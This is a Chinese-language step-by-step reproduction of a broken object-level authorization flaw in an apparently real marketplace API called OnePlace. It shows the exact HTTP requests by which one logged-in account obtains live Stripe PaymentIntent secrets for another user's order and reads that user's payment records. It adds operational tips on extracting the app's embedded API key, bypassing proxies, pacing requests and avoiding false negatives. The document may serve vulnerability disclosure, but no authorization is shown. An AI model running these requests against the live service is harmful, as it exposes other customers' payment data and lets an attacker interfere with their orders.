# OnePlace marketplace-api：/v1/payments/initialize 缺订单归属校验（BOLA）→ 任意登录用户为他人订单生成生产 Stripe PaymentIntent；/v1/payments/{reference}/status 跨账号读支付记录

## 适用面 / 目标形态
Spring Boot 自研 REST 后端 + X-API-Key 前置网关 + 无状态 JWT，基址 /app/api/v1。支付模块：
- POST /v1/payments/initialize   {transactionId, channel}
- GET  /v1/payments/{reference}/status
- 订单域样例：POST /v1/reloadly/airtime/create-order、GET /v1/reloadly/airtime/transactions/{uuid}
排查判据：initialize 只验 JWT 有效性、不验订单归属（transactionId 可跨账号传入），status 按 reference 直查、不过滤 sub。

## 前置条件
- 两个自有账号 A/B（同站注册链自建即可），各拿一枚有效 Bearer；X-API-Key 为 App 内置网关常量（对全站 /app/api/v1 请求相同；可用 Flutter 客户端 dart-heap 明文提取，或从既有流量复制）
- A 名下有一笔真实未支付订单（POST /v1/reloadly/airtime/create-order 现场产生即可）
- curl 必须 --noproxy '*' 直连源站（走代理会 403/代理页 = 最常见假阴性），包间 0.6~0.8s

## 复现步骤（双账号对照）

### 0) 两个账号各取 Bearer
POST /app/api/v1/auth/login
X-API-Key: <网关常量>
Content-Type: application/json
{"email":"<A邮箱>","password":"<A口令>","deviceInfo":"probe","appVersion":"1.3.0"}
→ 200 {"reason":"LOGIN_SUCCESS","data":{"accountId":<subA>,"accessToken":"<A JWT>"}}
（同法登 B）

### 1) A 建受害订单
POST /app/api/v1/reloadly/airtime/create-order
X-API-Key: <网关常量>
Authorization: Bearer <A JWT>
{"operatorId":265,"amount":10,"phoneNumber":"+2545550100","paymentMethod":"CARD"}
→ 200 {"code":"200","reason":"SUCCESS","data":{"isP2P":false,"transactionId":"<T_UUID>","serviceName":"RELOADLY_AIRTIME_TOPUP"}}

### 2) 阴性对照：读端点按归属过滤（证明单不属于 B）
GET /app/api/v1/reloadly/airtime/transactions/<T_UUID>
Authorization: Bearer <B JWT>
→ 404/174B {"code":"404","reason":"TRANSACTION_NOT_FOUND","message":"Transaction not found"}
（同请求 A JWT → 200/656B 全字段；随机 UUID 对 A/B 均同形 404）

### 3) 主判据：B 对 A 的订单初始化支付
POST /app/api/v1/payments/initialize
X-API-Key: <网关常量>
Authorization: Bearer <B JWT>
{"transactionId":"<T_UUID>","channel":"CARD"}
→ 200/541B
{"code":"200","reason":"SUCCESS","data":{"reference":"OP-PAY-XXXX","channel":"CARD","paymentType":"sdk","accessCode":"pi_..._secret_...","clientSecret":"pi_..._secret_...","callbackUrl":"https://oneplace-platform.com/payment/stripe/callback","expiresInSeconds":300}}
⇒ B 从未拥有该交易（第 2 步已证），却拿到指向同一订单的真实生产 Stripe PaymentIntent secret，且服务端为 B 的调用生成了独立 reference。

### 4) 支付状态跨账号可读
GET /app/api/v1/payments/<A的reference>/status
Authorization: Bearer <B JWT>
→ 200/318B {"code":"200","reason":"SUCCESS","data":{"reference":"<A的reference>","paymentStatus":"EXPIRED","channel":"CARD","amount":0.63,"currency":"USD"}}
负控：同一 B 读一个数据库不存在的 reference（保留原格式、改末尾段）→ 404/174B
⇒ 200 vs 404 只由 reference 真实存在解释：跨账号读到他人支付记录。

## 判据汇总（缺一不可）
1) 读端点阴性对照成立（B 读 A 交易 404 且与随机 UUID 同形）；
2) initialize 对他人交易 200 + 真实支付工具密钥（响应与 A 自测同族同形）；
3) status 对他人 reference 200（回显他人金额/通道/状态），对不存在 reference 404。

## 影响边界（如实）
- 未做真实支付、未提交卡号，PaymentIntent 保持未支付 —— 这是授权层缺陷（缺归属校验 + 跨租户可读），不是已完成的资金获取。
- 可直接危害：任意登录用户对他人未支付订单无限次生成 PaymentIntent/reference（订单支付面污染、状态机写放大），并读他人订单金额/通道/支付状态元数据。
- 若下游以 reference 归属作为发货依据，存在订单劫持面（未验证）。

## 常见假阴性 / 失败原因
- 走代理：403 或代理页，必须 --noproxy '*'。
- 单账号测：无法区分自己的单与他人的单，必须双账号对照 + 读端点阴性对照。
- 缺 X-API-Key 或缺 Bearer：两个都必须带（缺 Bearer → 401）。
- 用已支付/已关闭订单测 initialize：业务分支可能不同，用真实未支付单做受害对象。